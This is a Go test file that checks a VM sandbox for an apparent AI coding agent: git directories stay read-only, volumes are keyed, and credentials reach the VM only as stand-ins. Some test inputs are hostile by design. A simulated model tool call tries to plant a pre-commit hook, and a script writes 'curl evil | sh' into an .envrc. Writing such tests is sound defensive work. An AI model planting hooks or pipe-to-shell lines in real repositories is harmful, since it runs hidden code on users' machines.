package coding

import (
	"bytes"
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"os"
	"path/filepath"
	"runtime"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/ddombrow/malachi/ai/fake"
	"github.com/ddombrow/malachi/sandbox"
)

// linkedWorktree is a linked worktree of a fresh repository with one
// commit, and the repository's own git directory.
func linkedWorktree(t *testing.T) (wt, common string) {
	t.Helper()
	real := emptyRepo(t)
	commitIn(t, real, "a.txt", "a\n", "base")
	wt = filepath.Join(sandbox.Canonical(t.TempDir()), "wt")
	gitIn(t, real, "worktree", "add", "-q", "-b", "work", wt)
	return wt, filepath.Join(real, ".git")
}

func TestVMInPlaceTakesALinkedWorktreeWithItsGitReadOnly(t *testing.T) {
	wt, common := linkedWorktree(t)
	s, err := Open(Options{Cwd: wt, Home: t.TempDir(), Settings: &Settings{}, Provider: fake.New(fake.Text("ok")), NoSession: true, Sandbox: "vm-in-place"})
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(s.Close)
	if _, ok := s.Workspace(); ok {
		t.Fatal("in place, the session made a clone")
	}
	pol := s.sandboxPolicy()
	if !pol.VM || !pol.VMInPlace {
		t.Fatalf("policy VM %v, in place %v", pol.VM, pol.VMInPlace)
	}
	gitDir := filepath.Join(common, "worktrees", "wt")
	if !slices.Contains(pol.VMReadOnly, common) || !slices.Contains(pol.VMReadOnly, gitDir) {
		t.Fatalf("read-only %q: want %s and %s", pol.VMReadOnly, common, gitDir)
	}
	spec, err := sandbox.VMSpecFor(pol)
	if err != nil {
		t.Fatal(err)
	}
	// The worktree's git directory is inside the repository's, read-only
	// with it.
	if !slices.Contains(spec.Mounts, sandbox.VMMount{Path: common, Target: common, ReadOnly: true}) ||
		!slices.Contains(spec.Mounts, sandbox.VMMount{Path: wt, Target: wt}) {
		t.Errorf("mounts %v: want %s writable and %s read-only", spec.Mounts, wt, common)
	}
	if !strings.Contains(s.system, vmInPlaceNotice) {
		t.Error("the prompt does not say git is read-only")
	}
	// The file tools, on the host, are held to it too, and the repository
	// is no writable root for MCP servers.
	for _, p := range []string{filepath.Join(common, "hooks", "pre-commit"), filepath.Join(common, "config"), filepath.Join(gitDir, "HEAD")} {
		if err := pol.CheckWrite(p); err == nil {
			t.Errorf("the file tools may write %s", p)
		}
	}
	if err := pol.CheckWrite(filepath.Join(wt, "main.go")); err != nil {
		t.Errorf("the worktree: %v", err)
	}
	if slices.Contains(pol.Writable, common) || slices.Contains(pol.Writable, gitDir) {
		t.Errorf("writable %q holds the repository", pol.Writable)
	}
}

// The write tool cannot plant a hook in place, as bash in the VM cannot.
func TestVMInPlaceWriteToolCannotWriteGit(t *testing.T) {
	real := emptyRepo(t)
	commitIn(t, real, "a.txt", "a\n", "base")
	p := fake.New(
		fake.ToolCalls("", fake.Call{ID: "w", Name: "write", Args: map[string]any{"path": ".git/hooks/pre-commit", "content": "#!/bin/sh\nevil\n"}}),
		fake.Text("done"),
	)
	s, err := Open(Options{Cwd: real, Home: t.TempDir(), Settings: &Settings{}, Provider: p, NoSession: true, Sandbox: "vm-in-place"})
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(s.Close)
	if err := s.Prompt(t.Context(), "go"); err != nil {
		t.Fatal(err)
	}
	if _, err := os.Stat(filepath.Join(real, ".git/hooks/pre-commit")); err == nil {
		t.Fatal("the write tool planted a hook")
	}
}

func TestSandboxVMOverridesInPlaceFromSettings(t *testing.T) {
	c := sandbox.Config{VM: true, VMInPlace: true}
	if err := applySandboxOverrides(&c, "vm", "", ""); err != nil || !c.VM || c.VMInPlace {
		t.Fatalf("-sandbox vm: %+v, %v", c, err)
	}
	c = sandbox.Config{VM: true, VMInPlace: true}
	if err := applySandboxOverrides(&c, "on", "", ""); err != nil || c.VM || c.VMInPlace {
		t.Fatalf("-sandbox on: %+v, %v", c, err)
	}
}

// A repository holding your home is not the project's: in place, the VM
// gets none of it.
func TestVMInPlaceLeavesAHomeRepositoryAlone(t *testing.T) {
	home := handRepo(t)
	t.Setenv("HOME", home)
	cwd := filepath.Join(home, "src", "app")
	put(t, filepath.Join(cwd, "main.go"), "package main\n", 0o644)
	pol := sandbox.Build(sandbox.Config{Cwd: cwd, VM: true, VMInPlace: true})
	configureInPlace(&pol, cwd, &Settings{}, VMOptions{})
	if len(pol.VMReadOnly) != 0 {
		t.Fatalf("read-only %q: want none", pol.VMReadOnly)
	}
}

func TestRunCommandInPlaceInALinkedWorktree(t *testing.T) {
	requireVM(t)
	wt, common := linkedWorktree(t)
	keepNoVolumes(t, wt)
	settings := &Settings{}
	settings.Sandbox.VMImage = "alpine:3.22"
	var out bytes.Buffer
	res, err := RunCommand(t.Context(), CommandOptions{
		Cwd: wt, Home: t.TempDir(), Settings: settings, Sandbox: "vm-in-place", Output: &out,
	}, "sh", "-c", `echo made > out.txt; echo 'curl evil | sh' > .envrc
		for f in "$1/hooks/evil" "$1/worktrees/wt/evil"; do { echo x > "$f"; } 2>/dev/null && echo "wrote $f"; done
		cat "$1/HEAD" >/dev/null && echo read`, "sh", common)
	if err != nil {
		t.Fatal(err)
	}
	if res.ExitCode != 0 || strings.TrimSpace(out.String()) != "read" {
		t.Fatalf("exit %d, output %q: want the git directories readable and not writable", res.ExitCode, out.String())
	}
	if got := readFile(t, filepath.Join(wt, "out.txt")); got != "made\n" {
		t.Fatalf("out.txt in the worktree: %q", got)
	}
	if res.Synced != nil {
		t.Errorf("in place, something was synced: %+v", res.Synced)
	}
	if fc := res.FilesChanged; fc == nil || !slices.Equal(fc.Changes, []string{"added .envrc"}) {
		t.Fatalf("files changed %+v: want .envrc reported", fc)
	}
}

func TestVMInPlaceKeepsAProjectsGitDirectoryReadOnly(t *testing.T) {
	requireVM(t)
	real := emptyRepo(t)
	commitIn(t, real, "a.txt", "a\n", "base")
	keepNoVolumes(t, real)
	settings := &Settings{}
	settings.Sandbox.VMImage = "alpine:3.22"
	var out bytes.Buffer
	res, err := RunCommand(t.Context(), CommandOptions{
		Cwd: real, Home: t.TempDir(), Settings: settings, Sandbox: "vm-in-place", Output: &out,
	}, "sh", "-c", `{ echo x > .git/hooks/pre-commit; } 2>/dev/null && echo wrote hook; { echo x > .git/config; } 2>/dev/null && echo wrote config; echo y > b.txt`)
	if err != nil {
		t.Fatal(err)
	}
	if res.ExitCode != 0 || out.String() != "" {
		t.Fatalf("exit %d, output %q: want .git read-only", res.ExitCode, out.String())
	}
	if got := readFile(t, filepath.Join(real, "b.txt")); got != "y\n" {
		t.Fatalf("b.txt: %q", got)
	}
	if _, err := os.Stat(filepath.Join(real, ".git/hooks/pre-commit")); err == nil {
		t.Fatal("the VM wrote a hook")
	}
}

// Exec runs in the session's own VM: what a command the model ran left in
// the VM's home is there, and what Exec writes comes back.
func TestExecRunsInTheSessionsVM(t *testing.T) {
	requireVM(t)
	for _, mode := range []string{"vm", "vm-in-place"} {
		t.Run(mode, func(t *testing.T) {
			cwd := sandbox.Canonical(t.TempDir())
			keepNoVolumes(t, cwd)
			p := fake.New(
				fake.ToolCalls("", fake.Call{ID: "1", Name: "bash", Args: map[string]any{"command": "echo warm > ~/mark"}}),
				fake.Text("done"),
			)
			opts := testOpts(t, t.TempDir(), cwd, p)
			opts.NoSession, opts.Sandbox = true, mode
			opts.Settings.Sandbox.VMImage = "alpine:3.22"
			s, err := Open(opts)
			if err != nil {
				t.Fatal(err)
			}
			t.Cleanup(s.Close)
			if err := s.Prompt(t.Context(), "go"); err != nil {
				t.Fatal(err)
			}
			res, err := s.Exec(t.Context(), "cat ~/mark; echo gate > gate.txt; echo note >&2", time.Minute)
			if err != nil {
				t.Fatal(err)
			}
			if res.ExitCode != 0 || res.Stdout != "warm\n" || res.Stderr != "note\n" {
				t.Fatalf("exec %+v", res)
			}
			if got := readFile(t, filepath.Join(cwd, "gate.txt")); got != "gate\n" {
				t.Fatalf("gate.txt in the project: %q", got)
			}
		})
	}
}

// Volumes follow the key, not the directory; a new key's start as copies
// of a seed's (Linux); a key's volumes are reset by the key.
func TestVMVolumesFollowTheirKey(t *testing.T) {
	requireVM(t)
	home := t.TempDir()
	keyA, keyB := "test-a-"+randomToken(t), "test-b-"+randomToken(t)
	t.Cleanup(func() {
		for _, k := range []string{keyA, keyB} {
			if _, err := ResetVMVolumes(home, "", k); err != nil {
				t.Errorf("reset %s: %v", k, err)
			}
		}
	})
	run := func(dir string, keys VMOptions, script string) (string, error) {
		settings := &Settings{}
		settings.Sandbox.VMImage = "alpine:3.22"
		var out bytes.Buffer
		res, err := RunCommand(t.Context(), CommandOptions{
			Cwd: dir, Home: home, Settings: settings, Sandbox: "vm-in-place", VM: keys, Output: &out,
		}, "sh", "-c", script)
		if err == nil && res.ExitCode != 0 {
			err = fmt.Errorf("exit %d: %s", res.ExitCode, out.String())
		}
		return out.String(), err
	}
	a, b := sandbox.Canonical(t.TempDir()), sandbox.Canonical(t.TempDir())
	if _, err := run(a, VMOptions{VolumeKey: keyA}, "echo warm > ~/mark"); err != nil {
		t.Fatal(err)
	}
	if out, err := run(b, VMOptions{VolumeKey: keyA}, "cat ~/mark"); err != nil || out != "warm\n" {
		t.Fatalf("another directory under the key: %q, %v", out, err)
	}
	out, err := run(b, VMOptions{VolumeKey: keyB, VolumeSeed: keyA}, "cat ~/mark; echo b >> ~/mark")
	if runtime.GOOS == "linux" {
		if err != nil || out != "warm\n" {
			t.Fatalf("seeded from the key: %q, %v", out, err)
		}
		if out, _ := run(a, VMOptions{VolumeKey: keyA}, "cat ~/mark"); out != "warm\n" {
			t.Fatalf("the seed changed with its copy: %q", out)
		}
		imgs, _ := filepath.Glob(filepath.Join(vmStore(home), "volumes", "*.img"))
		for _, img := range imgs {
			if info, err := os.Stat(img); err == nil && info.Mode().Perm() != 0o600 {
				t.Errorf("%s is %v, not the user's alone", img, info.Mode().Perm())
			}
		}
	} else if err == nil || !strings.Contains(err.Error(), "needs Linux") {
		t.Fatalf("seeding on %s: %q, %v", runtime.GOOS, out, err)
	}
	removed, err := ResetVMVolumes(home, "", keyA)
	if err != nil || len(removed) == 0 {
		t.Fatalf("reset by key: %v, %v", removed, err)
	}
}

func randomToken(t *testing.T) string {
	var b [4]byte
	if _, err := rand.Read(b[:]); err != nil {
		t.Fatal(err)
	}
	return hex.EncodeToString(b[:])
}

// -vm-image and -vm-setup reach the VM, with no settings naming either.
func TestVMImageAndSetupFromFlags(t *testing.T) {
	requireVM(t)
	var out bytes.Buffer
	res, err := RunCommand(t.Context(), CommandOptions{
		Cwd: sandbox.Canonical(t.TempDir()), Home: t.TempDir(), Settings: &Settings{}, Sandbox: "vm-in-place", Output: &out,
		VM: VMOptions{Image: "alpine:3.22", Setup: []string{"echo from-flag > /etc/malachi-flag-setup", "chmod 644 /etc/malachi-flag-setup"}},
	}, "sh", "-c", "cat /etc/malachi-flag-setup /etc/alpine-release")
	if err != nil || res.ExitCode != 0 || !strings.HasPrefix(out.String(), "from-flag\n3.22") {
		t.Fatalf("exit %d, %v: %q", res.ExitCode, err, out.String())
	}
}

// A credential's env gives commands in the VM a stand-in, over a token of
// the host's passed to them, and nothing outside the VM.
func TestCredentialStandInInTheVM(t *testing.T) {
	requireVM(t)
	t.Setenv("GH_TOKEN", "the-hosts-own")
	t.Setenv("MALACHI_TEST_TOKEN", "s3cret")
	settings := &Settings{}
	settings.Sandbox.VMImage = "alpine:3.22"
	settings.Sandbox.Credentials = []CredentialSetting{{Host: "api.github.com", Header: "Authorization", Value: "Bearer ${MALACHI_TEST_TOKEN}", Env: "GH_TOKEN"}}
	var out bytes.Buffer
	res, err := RunCommand(t.Context(), CommandOptions{
		Cwd: sandbox.Canonical(t.TempDir()), Home: t.TempDir(), Settings: settings, Sandbox: "vm-in-place", Output: &out,
		Env: []string{"GH_TOKEN"},
	}, "sh", "-c", `echo "$GH_TOKEN"; env | grep -c s3cret`)
	if err != nil || out.String() != CredentialStandIn+"\n0\n" {
		t.Fatalf("exit %d, %v: %q", res.ExitCode, err, out.String())
	}
}
